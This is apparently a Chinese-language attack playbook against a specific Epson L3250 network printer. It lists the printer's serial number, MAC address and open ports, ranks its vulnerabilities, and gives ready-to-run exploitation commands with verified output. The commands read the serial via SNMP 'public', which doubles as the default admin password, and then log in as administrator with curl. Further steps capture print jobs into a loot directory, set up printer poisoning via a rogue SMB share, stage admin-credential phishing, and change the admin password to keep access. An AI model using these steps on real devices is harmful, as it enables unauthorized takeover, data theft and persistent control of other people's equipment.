# 打印机攻击面（Epson L3250 系列）

本环境实测对象：**Epson L3250 Series**（打印服务器 `EPSONACC7A0`，序列号 `XAHY637238`，MAC `64:C6:D2:AC:C7:A0`）。
端口：`80(upnp) 443(ssl/upnp) 515(printer) 631(upnp) 1865(私有) 9100(jetdirect)`；另 SNMP `161/udp` 开放。

## 漏洞清单（按可利用性排序）

| # | 漏洞 | 类型 | 实测状态 | 利用方式 |
|---|---|---|---|---|
| 1 | **CVE-2025-35970** — WebConfig 初始管理员密码默认等于序列号 | 弱口令/默认凭据 | ✅ **已验证**（登录成功，返回 `Administrator Logout`） | `POST /PRESENTATION/PSWD` 带 `session=<序列号>` |
| 2 | **SNMP 团体名 public 可读** | 信息泄露 | ✅ 已验证 | `snmpwalk -v2c -c public <IP> 1.3.6.1.2.1.1`，OID `1.3.6.1.2.1.43.5.1.1.17.1` 直接读序列号 → 推出管理员密码 |
| 3 | **9100 RAW / 515 LPD 无认证明文** | 未授权访问 | ✅ 端口开放 | 任意人可打印任意内容（社会工程用纸面通知）；流量可截获（见 `print_capture.py`） |
| 4 | **Web 管理面未授权信息暴露** | 信息泄露 | ✅ 已验证 | 未登录即可读 `/PRESENTATION/HTML/TOP/INDEX.HTML`（型号、状态） |
| 5 | **HTTP(80) 仅 307 跳 HTTPS，证书自签** | 中间人 | ✅ | 可 DNS 劫持 + 自签证书做假管理页钓管理员口令 |
| 6 | **UPnP/SSDP 暴露（1900/3702）** | 信息泄露/劫持 | ✅ | 可伪造同名打印机做“打印机投毒”（诱导客户端连接我方 SMB 驱动共享） |
| 7 | Wi-Fi Direct + WPS PIN `94229882` | 无线接入 | 待验证 | 离线 PixieDust 可还原 WiFi 密码（若 Wi-Fi Direct 开启） |
| 8 | 固件升级接口 | — | ❌ `/MENT/FIRMUP.html` 返回 404 | 本机型 WebConfig 无固件上传页，固件植入不可行 |

## 快速利用

```bash
# 1) SNMP 读序列号（=默认管理员口令）
snmpwalk -v2c -c public <IP> 1.3.6.1.2.1.43.5.1.1.17.1

# 2) 一键登录 + 采集（本目录脚本）
python3 epson_admin.py -t <IP>

# 3) 管理面可达页
curl -sk -b ck https://<IP>/PRESENTATION/HTML/NET/LAN.HTML

# 4) 打印内容截获（网关 DNAT 到本机 9100）
python3 print_capture.py -l 9100 -t <IP>:9100 -d /opt/loot/prints
```

## 已验证的回显

```
$ snmpget -v2c -c public 192.168.2.3 1.3.6.1.2.1.43.5.1.1.17.1
iso.3.6.1.2.1.43.5.1.1.17.1 = STRING: "XAHY637238"

$ curl -sk -i -X POST -d "session=XAHY637238&dummy=&from=top&trigger=set&access=https" \
        https://192.168.2.3/PRESENTATION/PSWD
HTTP/1.1 200 OK
Set-Cookie: EPSON_COOKIE_SESSION=session&9c94d51e-...; secure; path=/
location.href='/PRESENTATION/HTML/TOP/INDEX.HTML';

$ curl -sk -b ck https://192.168.2.3/PRESENTATION/HTML/TOP/INDEX.HTML | grep -o "Administrator Logout"
Administrator Logout        ← 管理员会话建立
```

## 附注

- 本机型**无打印作业日志**（固件不存内容/元数据），历史打印内容取不回；只能从网络侧截获**后续**打印。
- IP 会随 DHCP 漂移（本环境从 .59 漂到 .3），MAC/主机名 `EPSONACC7A0` 是稳定标识，用 `nmap -sn` + MAC OUI `Seiko Epson` 重新定位。
- 拿到 WebConfig 管理员可用于：修改 Wi-Fi 配置/网络参数（把打印机指向我们的 DNS，做端口/地址级劫持）、读取共享名、改管理员密码（持久化）。
